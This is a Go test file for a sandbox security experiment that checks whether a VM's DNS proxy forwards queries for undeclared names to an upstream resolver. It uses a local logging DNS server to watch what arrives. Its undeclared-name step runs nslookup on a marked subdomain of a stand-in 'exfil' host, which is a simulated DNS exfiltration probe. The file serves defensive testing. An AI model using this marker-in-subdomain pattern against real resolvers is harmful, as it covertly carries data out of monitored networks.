package main

import (
	"encoding/binary"
	"errors"
	"fmt"
	"net"
	"slices"
	"strings"
	"sync"
	"time"

	experiment "la-boiste/experimentations/sdk"
)

// DNSExfiltration is T17: the DNS proxy of msb forwards to its upstream only
// the queries for declared names. The upstream is a logging DNS server on the
// host (DNS.Nameservers of the network config): no change of the host
// resolver, no external service.
type DNSExfiltration struct{ base }

var _ = experiment.Register(&DNSExfiltration{base{Info: experiment.Info{
	ID: "T17", Name: "dns-exfiltration", Domain: "network",
	Description: "The upstream resolver of the msb DNS proxy is a logging DNS server on the host. A query for the declared name example.com arrives (control). A query for an undeclared name with a random marker does not arrive. Observation: a marked subdomain of the declared name.",
}}})

func (x *DNSExfiltration) Run(e *experiment.E) {
	var d *dnsLogger
	var r *rig
	if e.Step("start-mcp-vm", func() (err error) {
		if d, err = startDNSLogger(); err != nil {
			return err
		}
		x.onCleanup(d.Close)
		e.Log("logging DNS server: 127.0.0.1:%d (udp)", d.Port)
		if r, err = x.newRig(e, "t17"); err != nil {
			return err
		}
		r.nameservers = []string{fmt.Sprintf("127.0.0.1:%d", d.Port)}
		return r.start("t17")
	}) != nil {
		return
	}
	query := func(name string) {
		res, err := r.VM.Exec(bg, "nslookup "+name+" 2>&1 | grep -c '^Address: '", 30*time.Second)
		if err != nil {
			e.Log("nslookup %s: %v", name, err)
			return
		}
		e.Log("nslookup %s: %s answer addresses", name, strings.TrimSpace(res.Stdout))
	}
	e.Step("declared-name-arrives", func() error {
		query("example.com")
		if !d.Wait("example.com", 5*time.Second) {
			return fmt.Errorf("control: the query for example.com did not reach the logging server (seen: %q): the check proves nothing", d.Names())
		}
		return nil
	})
	marker := "lbx-" + randHex(6)
	e.Step("undeclared-name-not-forwarded", func() error {
		name := marker + ".exfil.example.net"
		query(name)
		if d.Wait(name, 3*time.Second) {
			return fmt.Errorf("the query for the undeclared name %s reached the upstream resolver: DNS exfiltration path", name)
		}
		e.Log("names seen by the logging server: %q", d.Names())
		return nil
	})
	e.Step("declared-subdomain", func() error {
		name := marker + ".example.com"
		query(name)
		got := d.Wait(name, 3*time.Second)
		e.Log("observation: a marked subdomain of the declared name reached the upstream resolver = %v", got)
		e.Measure("declared-subdomain-forwarded", b2f(got), "bool")
		return nil
	})
}

// dnsLogger is a minimal UDP DNS server: it records the question names and
// answers an A query with one fixed public address, other types with no
// answer.
type dnsLogger struct {
	Port  int
	conn  net.PacketConn
	mu    sync.Mutex
	names []string
}

func startDNSLogger() (*dnsLogger, error) {
	c, err := net.ListenPacket("udp", "127.0.0.1:0")
	if err != nil {
		return nil, err
	}
	d := &dnsLogger{Port: c.LocalAddr().(*net.UDPAddr).Port, conn: c}
	go d.serve()
	return d, nil
}

func (d *dnsLogger) Close() { d.conn.Close() }

func (d *dnsLogger) Names() []string {
	d.mu.Lock()
	defer d.mu.Unlock()
	return slices.Clone(d.names)
}

// Wait reports whether name arrives within timeout.
func (d *dnsLogger) Wait(name string, timeout time.Duration) bool {
	for end := time.Now().Add(timeout); ; time.Sleep(100 * time.Millisecond) {
		if slices.Contains(d.Names(), name) {
			return true
		}
		if time.Now().After(end) {
			return false
		}
	}
}

func (d *dnsLogger) serve() {
	buf := make([]byte, 1500)
	for {
		n, addr, err := d.conn.ReadFrom(buf)
		if err != nil {
			return
		}
		if resp, name, err := dnsAnswer(buf[:n]); err == nil {
			d.mu.Lock()
			d.names = append(d.names, name)
			d.mu.Unlock()
			d.conn.WriteTo(resp, addr) //nolint:errcheck // test server
		}
	}
}

// dnsAnswer parses the first question of a query and builds the answer.
func dnsAnswer(q []byte) ([]byte, string, error) {
	if len(q) < 12 || binary.BigEndian.Uint16(q[4:6]) < 1 {
		return nil, "", errors.New("no question")
	}
	var labels []string
	i := 12
	for {
		if i >= len(q) {
			return nil, "", errors.New("short name")
		}
		l := int(q[i])
		i++
		if l == 0 {
			break
		}
		if l > 63 || i+l > len(q) {
			return nil, "", errors.New("bad label")
		}
		labels = append(labels, string(q[i:i+l]))
		i += l
	}
	if i+4 > len(q) {
		return nil, "", errors.New("short question")
	}
	qtype := binary.BigEndian.Uint16(q[i : i+2])
	question := q[12 : i+4]
	h := make([]byte, 12)
	copy(h[0:2], q[0:2])                                         // ID
	binary.BigEndian.PutUint16(h[2:4], 0x8080|uint16(q[2]&1)<<8) // QR, RA, RD copied
	binary.BigEndian.PutUint16(h[4:6], 1)
	out := append(h, question...)
	if qtype == 1 { // A
		binary.BigEndian.PutUint16(out[6:8], 1)
		out = append(out, 0xc0, 0x0c, 0, 1, 0, 1, 0, 0, 0, 60, 0, 4, 93, 184, 215, 14)
	}
	return out, strings.ToLower(strings.Join(labels, ".")), nil
}
